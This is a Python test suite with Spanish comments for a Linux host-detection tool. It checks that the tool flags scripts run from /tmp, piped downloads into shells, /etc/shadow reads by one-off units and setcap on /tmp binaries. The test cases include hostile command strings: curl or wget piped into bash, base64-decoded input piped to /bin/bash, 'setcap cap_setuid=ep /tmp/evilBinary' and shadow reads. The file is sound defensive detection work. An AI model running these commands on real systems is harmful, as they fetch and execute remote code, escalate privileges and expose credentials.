"""W12: un servicio que ejecuta un script desde un sitio escribible (`sh /tmp/x.sh`).

El gate niega a un servicio EJECUTAR un fichero de /tmp; leerlo con un intérprete es un exec de /bin/sh, el rodeo de
siempre. Medido con Atomic Red Team (T1059.004 «New script file in the tmp directory»): no lo veía nadie."""
import os

os.environ["ARX_LANG"] = "es"

import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from arx.modules import attack, execwatch, procring, profile, response  # noqa: E402

NOW = datetime(2026, 12, 8, 12, 0, tzinfo=timezone.utc)


def ev(argv, exe=None, unit="system.slice/run-u42.service", **kw):
    exe = exe or f"/usr/bin/{argv[0]}"
    return {"pid": 999999, "start": 1, "exe": exe, "argv": argv, "unit": unit, "user": "root", "ppid": 1,
            "parent_exe": "/usr/lib/systemd/systemd", **kw}


class WritableScript(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)

    def test_un_script_de_tmp(self):
        self.assertEqual(execwatch.writable_script(ev(["bash", "/tmp/tmp.Xa1"])), "/tmp/tmp.Xa1")
        self.assertEqual(execwatch.writable_script(ev(["sh", "-e", "/dev/shm/.x"], exe="/usr/bin/dash")), "/dev/shm/.x")
        self.assertEqual(execwatch.writable_script(ev(["python3", "-u", "/var/tmp/a.py"], exe="/usr/bin/python3.12")),
                         "/var/tmp/a.py")
        self.assertEqual(execwatch.writable_script(ev(["perl", "/tmp/../tmp/p.pl"], exe="/usr/bin/perl5.36")),
                         "/tmp/p.pl")

    def test_el_codigo_en_linea_no_es_un_script(self):
        for argv, exe in ((["bash", "-c", "/tmp/x"], None), (["bash", "-ec", "true"], None),
                          (["sh", "-xc", "true"], "/usr/bin/dash"), (["python3", "-m", "http.server"], None),
                          (["python3", "-c", "print(1)"], None), (["perl", "-pe", "s/a/b/", "/tmp/f"], None),
                          (["php", "-r", "echo 1;"], "/usr/bin/php8.3"), (["node", "--eval", "1"], None),
                          (["ruby", "-e", "p 1"], None)):
            self.assertIsNone(execwatch.writable_script(ev(argv, exe=exe)), argv)

    def test_fuera_de_un_sitio_escribible_o_sin_interprete(self):
        self.assertIsNone(execwatch.writable_script(ev(["bash", "/usr/local/bin/backup.sh"])))
        self.assertIsNone(execwatch.writable_script(ev(["cat", "/tmp/x"])))
        self.assertIsNone(execwatch.writable_script(ev(["bash"])))
        self.assertIsNone(execwatch.writable_script(ev(["bash", "--login"])))

    def test_un_directorio_no_es_un_script(self):
        d = tempfile.mkdtemp(dir="/tmp" if os.path.isdir("/tmp") else None)
        if not d.startswith("/tmp/"):
            self.skipTest("sin /tmp")
        self.assertIsNone(execwatch.writable_script(ev(["perl", d])))

    def test_los_scriptlets_de_un_gestor_de_paquetes_no(self):
        with mock.patch.object(procring, "package_manager", lambda pid: pid == 4242):
            self.assertIsNone(execwatch.writable_script(ev(["sh", "/var/tmp/rpm-tmp.Ab12", "1"], exe="/usr/bin/bash",
                                                            ppid=4242)))
            self.assertEqual(execwatch.writable_script(ev(["sh", "/var/tmp/rpm-tmp.Ab12", "1"], exe="/usr/bin/bash",
                                                          ppid=7)), "/var/tmp/rpm-tmp.Ab12")


class Learned(unittest.TestCase):
    def subject(self, status="watching", until=NOW - timedelta(days=1), unit="chef-client.service"):
        return {"unit": unit, "status": status, "exec_until": until.isoformat(), "execs": []}

    def test_sin_perfil_o_de_un_solo_uso_no_sabe_nada(self):
        e = ev(["bash", "/tmp/x"])
        self.assertFalse(profile._writable_script_known(None, e, NOW, {}))
        self.assertFalse(profile._writable_script_known(self.subject(unit="run-u42.service"), e, NOW, {}))
        # systemd 257 (Debian 13) las llama de otra forma
        e2 = ev(["bash", "/tmp/x"], unit="system.slice/run-p104622-i104922.service")
        self.assertFalse(profile._writable_script_known(self.subject(unit="run-p104622-i104922.service"), e2, NOW, {}))
        self.assertTrue(profile._TRANSIENT_RE.match("run-r9f3a.service"))
        self.assertFalse(profile._TRANSIENT_RE.match("run-parts.service"))

    def test_se_aprende_por_interprete_mientras_se_observa(self):
        s = self.subject(status="observing")
        e = ev(["bash", "/tmp/chef-script123"], unit="system.slice/chef-client.service")
        self.assertTrue(profile._writable_script_known(s, e, NOW, {}))
        self.assertEqual(s["writable_scripts"], ["bash"])
        s["status"] = "watching"
        self.assertTrue(profile._writable_script_known(s, e, NOW, {}))       # lo aprendido sigue siendo normal
        py = ev(["python3", "/tmp/x.py"], exe="/usr/bin/python3", unit="system.slice/chef-client.service")
        self.assertFalse(profile._writable_script_known(s, py, NOW, {}))     # otro intérprete, no

    def test_sshd_no_se_mira_aqui(self):
        self.assertTrue(profile._writable_script_known(
            None, ev(["sh", "-e", "/tmp/akc"], unit="system.slice/system-sshd.slice/sshd@1-2:22-3:4.service"), NOW, {}))

    def test_mantenimiento_no_se_mira_y_cron_solo_avisa(self):
        self.assertTrue(profile._writable_script_known(
            None, ev(["sh", "/tmp/x"], unit="system.slice/apt-daily-upgrade.service"), NOW, {}))
        e = ev(["sh", "/tmp/x"], unit="system.slice/cron.service")
        self.assertFalse(profile._writable_script_known(self.subject(unit="cron.service"), e, NOW, {}))
        self.assertTrue(e.get("script_alert_only"))
        f = profile._exec_finding({**e, "script": "/tmp/x"}, "tmp_script")
        self.assertEqual(f["sev"], "med")
        self.assertTrue(f["target"]["alert_only"])


class Finding(unittest.TestCase):
    def test_alto_con_el_script_y_su_tecnica(self):
        e = ev(["bash", "/tmp/tmp.Xa1"], script="/tmp/tmp.Xa1")
        f = profile._exec_finding(e, "tmp_script")
        self.assertEqual((f["kind"], f["sev"]), ("unexpected_exec", "high"))
        self.assertEqual(f["target"]["script"], "/tmp/tmp.Xa1")
        self.assertTrue(f["harm"])                                   # con daño: se congela, no solo se aísla
        self.assertIn("/tmp/tmp.Xa1", f["detail"])
        self.assertEqual(attack.technique_ids("unexpected_exec", f["target"]), ["T1059.004"])
        self.assertEqual(attack.technique_ids("unexpected_exec", {"script": "/tmp/a.py", "exe": "/usr/bin/python3"}),
                         ["T1059.006"])
        self.assertEqual(attack.technique_ids("unexpected_exec", {"exe": "/usr/bin/bash"}), [])  # sin script: nada


class Evidence(unittest.TestCase):
    def test_copia_solo_de_un_fichero_normal_sin_seguir_enlaces(self):
        d = tempfile.mkdtemp()
        script, link = os.path.join(d, "x.sh"), os.path.join(d, "l.sh")
        Path(script).write_text("id\n")
        os.symlink("/etc/hostname", link)
        kept = []
        with mock.patch.object(response, "quarantine_file", lambda p, **k: kept.append((p, k)) or "/v/q-1-x.sh"):
            self.assertIn("q-1-x.sh", response._keep_script(script))
            self.assertIn("no es un fichero normal", response._keep_script(link))
            self.assertIn("ya no está", response._keep_script(os.path.join(d, "nada.sh")))
        self.assertEqual(kept, [(script, {"remove": False})])        # se copia, no se mueve


class Hot(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)
        profile._HOT.clear()
        self.addCleanup(profile._HOT.clear)

    def test_una_unidad_sin_perfil_se_congela_ya(self):
        e = ev(["bash", "/tmp/tmp.Xa1"])
        with mock.patch.object(profile, "_hot_subject_now", lambda unit: None):
            self.assertEqual(profile.hot_verdict(e), "tmp_script")
        self.assertEqual(e["script"], "/tmp/tmp.Xa1")

    def test_mientras_aprende_no_y_lo_aprendido_tampoco(self):
        e = ev(["bash", "/tmp/chef1"], unit="system.slice/chef-client.service")
        with mock.patch.object(profile, "_hot_subject_now", lambda unit: {"status": "observing"}):
            self.assertIsNone(profile.hot_verdict(e))
        profile._HOT["system.slice/chef-client.service"] = {"unit": "chef-client.service",
                                                             "writable_scripts": ["bash"], "execs": []}
        with mock.patch.object(profile, "_hot_subject_now", lambda unit: None):
            self.assertIsNone(profile.hot_verdict(e))

    def test_cron_mantenimiento_y_sshd_nunca_se_congelan(self):
        """sshd tiene su propia regla (lo que declara su configuración, antes de autenticar): un AuthorizedKeysCommand
        que es un script en /tmp lo decide ella (test_core, sshd-config-lab)."""
        for unit in ("system.slice/cron.service", "system.slice/unattended-upgrades.service",
                     "system.slice/system-sshd.slice/sshd@1-2:22-3:4.service", "system.slice/ssh.service"):
            with mock.patch.object(profile, "_hot_subject_now", lambda u: None):
                self.assertIsNone(profile.hot_verdict(ev(["sh", "/tmp/x"], unit=unit)), unit)


if __name__ == "__main__":
    unittest.main()


class OneOffUnitSecrets(unittest.TestCase):
    """Atomic Red Team T1003.008 («Access /etc/shadow»), como un servicio: una unidad de systemd-run no tiene perfil
    (nada aprendido) y su lectura de shadow se descartaba."""

    def test_una_unidad_de_un_solo_uso_que_lee_shadow_avisa(self):
        from arx.modules import filewatch
        evs = [{"unit": "system.slice/run-u42.service", "file": "/etc/shadow", "pid": 77, "start": 5,
                "exe": "/usr/bin/cat"},
               {"unit": "system.slice/run-u42.service", "file": "/etc/shadow", "pid": 78, "start": 6,
                "exe": "/usr/bin/cat"},
               {"unit": "system.slice/cron.service", "file": "/etc/shadow", "pid": 79, "start": 7,
                "exe": "/usr/sbin/cron"}]
        with mock.patch.object(filewatch, "drain", lambda: list(evs)):
            got = profile._read_events({}, NOW, {})
        self.assertEqual([(f["kind"], f["sev"], f["target"]["unit"]) for f in got],
                         [("sensitive_read", "high", "run-u42.service")])     # una vez; cron, no
        self.assertIn("systemd-run", got[0]["detail"])


class Piped(unittest.TestCase):
    """Atomic Red Team T1059.004 «Command-Line Interface» (`curl … | bash`) y «Obfuscated command line scripts»
    (`echo … | base64 -d | /bin/bash`): el intérprete lee su entrada; la línea de su padre lo delata."""

    def setUp(self):
        p = mock.patch.object(procring, "package_manager", lambda pid: False)
        p.start()
        self.addCleanup(p.stop)

    def test_una_descarga_o_lo_decodificado_por_una_tuberia(self):
        for title in ("sh -c curl -sS https://x.example/echo-art-fish.sh | bash",
                      "/bin/sh -c wget --quiet -O - https://x.example/a.sh | sudo bash -s",
                      "sh -c echo -n aWQ= | base64 -d |/bin/bash",
                      "bash -c curl -fsSL http://203.0.113.9/k.py | python3"):
            exe = "/usr/bin/python3" if title.endswith("python3") else "/usr/bin/bash"
            got = execwatch.writable_script(ev([os.path.basename(exe)], exe=exe, parent_title=title))
            self.assertTrue(got and got.startswith("| "), title)

    def test_lo_que_no_es_eso(self):
        for title in ("sh -c curl -s https://x.example/health > /dev/null; bash /usr/local/bin/ok.sh",
                      "sh -c echo hola | bash", "sh -c cat /etc/motd | bash", ""):
            self.assertIsNone(execwatch.writable_script(ev(["bash"], parent_title=title)), title)
        self.assertIsNone(execwatch.writable_script(ev(["bash", "-c", "id"],
                                                       parent_title="sh -c curl x | bash -c id")))

    def test_se_aprende_aparte_y_el_hallazgo_lo_dice(self):
        e = ev(["bash"], unit="system.slice/agent.service", script="| sh -c curl https://x | bash")
        self.assertEqual(profile._script_key(e), "|bash")
        s = {"unit": "agent.service", "status": "watching", "exec_until": (NOW - timedelta(days=1)).isoformat(),
             "execs": [], "writable_scripts": ["bash"]}
        self.assertFalse(profile._writable_script_known(s, e, NOW, {}))   # /tmp aprendido no vale para la tubería
        f = profile._exec_finding(e, "tmp_script")
        self.assertEqual(f["sev"], "high")
        self.assertIn("curl https://x | bash", f["detail"])
        self.assertEqual(attack.technique_ids("unexpected_exec", f["target"]), ["T1059.004"])


class SetcapFromAService(unittest.TestCase):
    """Atomic Red Team T1548.001 «Provide the SetUID capability to a file»: `setcap cap_setuid=ep /tmp/evilBinary`.
    El recorrido de cada hora solo veía los directorios de binarios; ahora también las zonas escribibles, y lo que pone
    `setcap` lanzado por un servicio se mira en el barrido."""

    def setUp(self):
        profile._CAPS_PENDING.clear()
        self.addCleanup(profile._CAPS_PENDING.clear)

    def test_el_recorrido_mira_las_zonas_escribibles(self):
        from arx.modules import recon
        for d in ("/tmp", "/var/tmp", "/dev/shm"):
            self.assertIn(d, recon.CAP_DIRS)

    def test_setcap_de_un_servicio_se_mira_al_terminar(self):
        from arx.modules import baseline, recon
        e = ev(["setcap", "cap_setuid=ep", "/tmp/evilBinary"], exe="/usr/sbin/setcap")
        self.assertEqual(profile._setcap_targets(e), ["/tmp/evilBinary"])
        self.assertEqual(profile._setcap_targets(ev(["bash", "/tmp/x"])), [])
        profile._CAPS_PENDING.append(("/tmp/evilBinary", 50, 1, "/usr/sbin/setcap", "system.slice/run-u7.service"))
        alive = {"v": True}
        with mock.patch.object(execwatch, "same_process", lambda pid, exe, start: alive["v"]), \
                mock.patch.object(recon, "caps_of", lambda p: "cap_setuid"), \
                mock.patch.object(baseline, "load", lambda: {"sets": {"file_caps": ["/usr/bin/ping|cap_net_raw"]}}):
            self.assertEqual(profile._caps_findings(), [])               # setcap aún corre: espera
            self.assertEqual(len(profile._CAPS_PENDING), 1)
            alive["v"] = False
            got = profile._caps_findings()
        self.assertEqual([(f["kind"], f["sev"], f["fp_key"]) for f in got],
                         [("file_caps_new", "crit", "file_caps_new|/tmp/evilBinary|cap_setuid")])   # la del recorrido
        self.assertIn("run-u7.service", got[0]["detail"])
        self.assertEqual(profile._CAPS_PENDING, [])

    def test_lo_que_la_base_conoce_o_sin_capacidades_no(self):
        from arx.modules import baseline, recon
        profile._CAPS_PENDING.append(("/usr/bin/ping", 50, 1, "/usr/sbin/setcap", "system.slice/x.service"))
        profile._CAPS_PENDING.append(("/tmp/none", 51, 1, "/usr/sbin/setcap", "system.slice/x.service"))
        with mock.patch.object(execwatch, "same_process", lambda *a: False), \
                mock.patch.object(recon, "caps_of", lambda p: "cap_net_raw" if p == "/usr/bin/ping" else None), \
                mock.patch.object(baseline, "load", lambda: {"sets": {"file_caps": ["/usr/bin/ping|cap_net_raw"]}}):
            self.assertEqual(profile._caps_findings(), [])
